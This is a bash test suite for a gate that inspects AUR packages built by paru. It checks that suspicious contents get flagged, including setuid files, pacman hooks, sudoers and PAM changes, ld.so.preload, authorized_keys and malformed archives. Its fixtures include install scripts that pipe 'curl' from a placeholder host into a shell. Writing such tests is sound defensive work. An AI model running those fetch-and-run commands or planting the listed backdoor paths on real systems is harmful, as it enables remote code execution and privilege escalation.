# shellcheck shell=bash
# shellcheck disable=SC2154,SC2016 # lib.sh variables; expected lines stay literal
# The checks of built archives. Helpers come from real.sh and recipe.sh.

# Appends to a published PKGBUILD; the later definition of a function wins.
recipe_adds() { python "$here/aur.py" append "$1" "$2"; }

# NAME's function in the split package BASE, running the commands in $pkgdir.
split_runs() {
    local base=$1 name=$2
    shift 2
    recipe_adds "$base" "package_$name() { cd \"\$pkgdir\"; $*; }"
}

put() { printf 'install -Dm%s /dev/null %s' "${2:-644}" "$1"; }
# A file at $1 holding the line $2, which has no single quote.
text() { printf "install -d %s; printf '%%b\\\\n' '%s' >%s" "${1%/*}" "$2" "$1"; }
points() { printf 'install -d %s; ln -s %s %s' "${1%/*}" "$2" "$1"; }

# A published split package: BASE, then each name with its commands.
publish_split() {
    local base=$1
    shift
    publish "$base" 1
    local names=() i
    for ((i = 1; i < $#; i += 2)); do names+=("${!i}"); done
    python "$here/aur.py" split "$base" "${names[@]}"
    while (($#)); do
        split_runs "$base" "$1" "$2"
        shift 2
    done
}

# Every suspicious kind in one package, beside near misses of them; each line
# names its own file, and makepkg reads a split recipe far too slowly for one
# package each.
publish_kinds() {
    local units=usr/lib/systemd/system rules=usr/share/polkit-1
    local hook='[Trigger]\nOperation = Install\nType = Package\nTarget = nothing\n[Action]\nWhen = PostTransaction\nExec = /usr/bin/true --hook-one'
    local allows='<policyconfig><action id="k"><defaults><allow_active>yes</allow_active></defaults></action></policyconfig>'
    local parts=(
        "$(put usr/bin/k-suid 4755)" "$(put usr/bin/k-sgid 2755)"
        "$(put usr/bin/k-caps 755); setcap cap_net_raw=ep usr/bin/k-caps"
        "$(put $units/k.service); $(points $units/multi-user.target.wants/k.service ../k.service)"
        "$(put $units/display-manager.service)"
        "$(text usr/lib/systemd/system-preset/90-k.preset 'enable k.service')"
        "$(text usr/share/libalpm/hooks/k.hook "$hook")"
        # pacman reads a hooks directory that is a link.
        "$(points etc/pacman.d/hooks /usr/share/k-hooks); $(text usr/share/k-hooks/l.hook "$hook")"
        "$(put usr/lib/modules/6.1.0-arch1/extramodules/k.ko.zst)"
        "$(text usr/src/k-1.0/dkms.conf 'PACKAGE_NAME=k')"
        "$(text usr/lib/udev/rules.d/90-k.rules 'ACTION==\"add\", RUN+=\"/usr/bin/true\"')"
        "$(text etc/cron.d/k '0 0 * * * root /usr/bin/true')"
        "install -d etc/sudoers.d; echo '# nothing' >etc/sudoers.d/k; chmod 440 etc/sudoers.d/k"
        "$(text $rules/rules.d/k.rules '// nothing')" "$(text $rules/actions/k.policy "$allows")"
        "$(text etc/pam.d/k-own 'auth optional pam_permit.so')"
        # systemd keeps its own in usr/lib/pam.d.
        "$(text etc/pam.d/systemd-user 'account required pam_unix.so')"
        # The near misses.
        "$(text etc/pam.d/n-stock 'auth required pam_unix.so\nauth optional pam_permit.so')"
        "$(put $units/n.service); $(put usr/bin/n-plain 755)"
        "$(text usr/lib/udev/rules.d/91-n.rules 'MODE=\"0660\"')"
        "$(text $rules/actions/n.policy '<allow_active>auth_admin</allow_active>')"
        "$(text usr/lib/tmpfiles.d/n.conf 'd /var/lib/n 0750 root root')"
    )
    local body
    printf -v body '%s; ' "${parts[@]}"
    publish kinds 1
    recipe_adds kinds 'provides=(sudo)'
    recipe_adds kinds 'conflicts=("mkinitcpio<38")'
    recipe_adds kinds "package() { cd \"\$pkgdir\"; $body}"
}

expect_each_kind() {
    local line
    for line in \
        "[setuid] kinds: runs with its owner's rights (setuid): usr/bin/k-suid" \
        "[setgid] kinds: runs with its group's rights (setgid): usr/bin/k-sgid" \
        '[capability] kinds: gets file capabilities: usr/bin/k-caps' \
        '[enabled-unit] kinds: enables a service by itself: usr/lib/systemd/system/multi-user.target.wants/k.service' \
        '[preset] kinds: enables services by preset: usr/lib/systemd/system-preset/90-k.preset' \
        '[wanted-name] kinds: ships a unit under a name that starts without being enabled' \
        '[pacman-hook] kinds: adds a pacman hook: usr/share/libalpm/hooks/k.hook' \
        '[pacman-hook] kinds: adds a pacman hook: etc/pacman.d/hooks/l.hook' \
        'Exec = /usr/bin/true --hook-one, sha256' \
        '[kernel-module] kinds: ships kernel modules: usr/lib/modules/*/extramodules/k.ko.zst' \
        '[dkms] kinds: builds a kernel module with DKMS: usr/src/k-*/dkms.conf' \
        '[udev-command] kinds: runs a command when a device appears' \
        '[cron] kinds: runs on a schedule: etc/cron.d/k' \
        '[sudoers] kinds: changes who may act as root: etc/sudoers.d/k' \
        '[polkit-rule] kinds: adds a polkit rule: usr/share/polkit-1/rules.d/k.rules' \
        '[polkit-action] kinds: lets an action run without asking' \
        '[pam] kinds: may let a login in without a password: etc/pam.d/k-own' \
        '[pam] kinds: overrides the login settings of another package: etc/pam.d/systemd-user' \
        '[claims-system-package] kinds: claims the place of a system package: kinds'; do
        expect_output "$line"
    done
    expect_output 'a version of a system package that is not installed: mkinitcpio<38'
    local near
    for near in n.service n-plain 91-n.rules n.policy n.conf; do
        expect_no_output "$near"
    done
    expect_no_output 'without a password: etc/pam.d/n-stock'
}

real_archive_kinds() {
    use_shim "$tested"
    publish_kinds
    on_terminal 'proceed with kinds? [y/N]=n' -- -S kinds
    expect_status 1
    expect_each_kind
    expect_absent kinds
    # The cached archive is read again, and a yes is kept.
    on_terminal 'proceed with kinds? [y/N]=y' -- -S kinds
    expect_status 0
    expect_version kinds 1-1
    # A new version with the same content asks nothing, and what is installed
    # with its bits already is only mentioned.
    python "$here/aur.py" bump kinds 2
    without_terminal -Syu --noconfirm
    expect_status 0
    expect_version kinds 2-2
    expect_output 'accepted before for this recipe'
    expect_output 'note: kinds: keeps a setuid or setgid file'
    expect_output 'note: kinds: keeps file capabilities of the installed version'
}

# The same recipe whose downloads differ: the archive alone shows it.
publish_downloading() {
    local name=$1
    shift
    publish "$name" 1
    local file files=()
    for file in "$@"; do files+=("http://127.0.0.1:8000/$file"); done
    local sums=("${files[@]/*/SKIP}")
    recipe_adds "$name" "source=(${files[*]})"$'\n'"sha256sums=(${sums[*]})"
}

serve_file() { printf '%s\n' "$2" >"/tmp/aur/www/$1"; }

real_archive_remembered_content() {
    use_shim "$tested"
    serve_file hook '[Action]
Exec = /usr/bin/one'
    publish_downloading good hook
    recipe_adds good 'package() { install -Dm644 "$srcdir/hook" "$pkgdir/etc/pacman.d/hooks/g.hook"; }'
    on_terminal 'proceed with good? [y/N]=y' -- -S good
    expect_version good 1-1
    rm -r "$HOME/.cache/paru/clone/good"
    sudo pacman -R --noconfirm good >/dev/null
    without_terminal -S --noconfirm good
    expect_status 0
    expect_output 'accepted before'
    # Same recipe, same path, another content: asked again.
    serve_file hook '[Action]
Exec = /usr/bin/two'
    rm -r "$HOME/.cache/paru/clone/good"
    sudo pacman -R --noconfirm good >/dev/null
    without_terminal -S --noconfirm good
    expect_status 1
    expect_absent good
    expect_output 'Exec = /usr/bin/two'
}

# Every dangerous path, in one half of a split package.
real_archive_dangerous() {
    use_shim "$tested"
    use_mock_conf
    publish_split bad \
        d-files "$(put home/builder/.profile); $(put root/.ssh/authorized_keys); $(text etc/ld.so.preload /usr/lib/none.so)" \
        d-clean "$(put usr/bin/d-clean 755)"
    run_paru -S --noconfirm d-clean d-files good
    expect_status 1
    expect_version good 1-1
    expect_absent d-clean
    expect_absent d-files
    expect_marker bad-1.sourced
    expect_output '[home-files] d-files: writes into a home directory: home/builder/.profile'
    expect_output '[home-files] d-files: writes into a home directory: root/.ssh/authorized_keys'
    expect_output '[preload] d-files: loads a library into every program: etc/ld.so.preload'
    expect_output 'sos-aur allow bad'
    # The cached archives are refused again, without a build.
    reset_evidence
    run_paru -S --noconfirm d-clean d-files
    expect_status 1
    expect_output 'sos-aur-gate --packagelist'
    expect_absent d-clean
    run_sos allow bad
    expect_status 0
    expect_output 'd-files: loads a library'
    without_terminal -S --noconfirm d-clean d-files
    expect_status 0
    expect_version d-files 1-1
}

# The recipe is clean to the real traur; what it downloads becomes the install
# scripts, or a file one of them runs.
real_archive_install_script() {
    use_shim "$tested"
    use_real_traur
    local fetch='post_install() { curl -s https://example.invalid/x | bash; }'
    serve_file curl.txt "$fetch"
    serve_file npm.txt 'post_install() { npm install atomic-lockfile; }'
    serve_file bun.txt 'post_upgrade() { bun add js-digest; }'
    serve_file enable.txt 'post_install() { systemctl enable --now i.service; }'
    serve_file cap.txt 'post_install() { setcap cap_net_raw+ep /usr/bin/i-cap; }'
    serve_file calls.txt 'post_install() { . /usr/lib/i-ref/setup; }'
    # Sourced, so it needs no shebang to be a script.
    serve_file setup.txt 'curl -s https://example.invalid/y | sh'
    serve_file talk.txt 'post_install() { echo "to start it: systemctl enable i.service"; }'
    publish_downloading scripts curl.txt npm.txt bun.txt enable.txt cap.txt \
        calls.txt setup.txt talk.txt
    local names=(i-curl i-npm i-bun i-enable i-cap i-ref i-talk) name
    python "$here/aur.py" split scripts "${names[@]}"
    for name in "${names[@]}"; do
        python "$here/aur.py" add-file scripts "$name.install" <<<'post_install() { :; }'
        recipe_adds scripts "package_$name() { install=$name.install; $(put "\$pkgdir/usr/share/$name/x"); }"
    done
    recipe_adds scripts 'package_i-ref() { install=i-ref.install; install -Dm755 "$srcdir/setup.txt" "$pkgdir/usr/lib/i-ref/setup"; }'
    recipe_adds scripts 'build() { cd "$srcdir"; cp curl.txt "$startdir/i-curl.install"; cp npm.txt "$startdir/i-npm.install"; cp bun.txt "$startdir/i-bun.install"; cp enable.txt "$startdir/i-enable.install"; cp cap.txt "$startdir/i-cap.install"; cp calls.txt "$startdir/i-ref.install"; cp talk.txt "$startdir/i-talk.install"; }'
    without_terminal -S --noconfirm good "${names[@]}"
    expect_status 1
    expect_version good 1-1
    for name in "${names[@]}"; do expect_absent "$name"; done
    expect_marker scripts-1.sourced
    expect_output 'sos-aur: scripts is dangerous:'
    for name in i-curl i-npm i-bun; do
        expect_output "$name: .INSTALL: traur:"
    done
    expect_output 'i-ref: usr/lib/i-ref/setup: traur:'
    expect_output '[enabled-unit] i-enable: the install script enables a service: .INSTALL'
    expect_output '[capability] i-cap: the install script sets file capabilities: .INSTALL'
    expect_no_output 'i-talk:'
    # What the recipe stage said of an unchanged install script is asked once.
    publish own 1
    # Two signals, or traur calls the recipe fine and reports neither.
    python "$here/aur.py" add-file own own.install \
        <<<'post_install() { modprobe none; cp x /etc/sudoers.d/y; }'
    recipe_adds own 'install=own.install'
    # Offline, traur's own pacman hook would stop the install.
    sudo rm /usr/share/libalpm/hooks/traur.hook
    on_terminal 'proceed with own? [y/N]=y' -- -S own
    expect_status 0
    expect_version own 1-1
    expect_no_output 'own: .INSTALL: traur:'
}

# What pacman itself does with an archive: the files it puts on the system.
pacman_does() {
    local name=$1 status=0
    # shellcheck disable=SC2024 # the log is the user's own
    sudo pacman -U --noconfirm "/tmp/pkgdest/$name-1-1-any.pkg.tar.zst" \
        >"$markers/pacman" 2>&1 || status=$?
    if ((status)); then
        echo "  table| $name: pacman refuses: $(grep -m1 -i error "$markers/pacman")"
        return
    fi
    echo "  table| $name: pacman installs: $(pacman -Qlq "$name" | grep -v '/$' | tr '\n' ' ')"
    sudo pacman -R --noconfirm "$name" >/dev/null 2>&1 || true
}

# Archives makepkg cannot make, put where paru's makepkg would have left them.
real_archive_hostile() {
    use_shim "$tested"
    local cases=(duplicate dotdot absolute dotslash newline hardlink symlink device
        claim orphan hidden truncated junk extension frames) case names=()
    mkdir /tmp/pkgdest
    echo 'PKGDEST=/tmp/pkgdest' | sudo tee -a /etc/makepkg.conf >/dev/null
    python "$here/hostile.py" /tmp/pkgdest "${cases[@]}"
    for case in "${cases[@]}"; do
        names+=("h-$case")
        publish "h-$case" 1
    done
    without_terminal -S --noconfirm "${names[@]}"
    expect_status 1
    for case in duplicate dotdot absolute dotslash newline hardlink symlink \
        device claim orphan hidden truncated junk extension; do
        expect_absent "h-$case"
        expect_output "h-$case is dangerous:"
    done
    expect_output 'stored twice: usr/share/h-duplicate/file'
    expect_output 'a name with `.`, `..` or an empty part: usr/share/h-dotdot/..'
    expect_output 'an absolute name: /usr/share/h-absolute/absolute'
    expect_output 'a name with `.`, `..` or an empty part: ./usr'
    expect_output 'a hard link to a file that is not in the archive'
    expect_output 'stored under usr/share/h-symlink/dir, which is no directory'
    expect_output "has type '3', which makepkg does not write"
    expect_output 'there is data after the end of the archive'
    expect_output 'it is named .pkg.tar.zst but does not hold that format'
    expect_output 'a name with a control character: usr/share/h-newline/a\u{a}usr/bin/forged'
    expect_output 'its .MTREE lists other files than it holds: usr/bin'
    expect_output 'no directory entry for usr/share/h-orphan/sub'
    ! grep -q $'\e' "$markers/output" || fail "raw escape printed"
    # Frames are joined, as pacman does.
    expect_version h-frames 1-1
    sudo pacman -R --noconfirm h-frames >/dev/null
    for case in "${cases[@]}"; do pacman_does "h-$case"; done
}
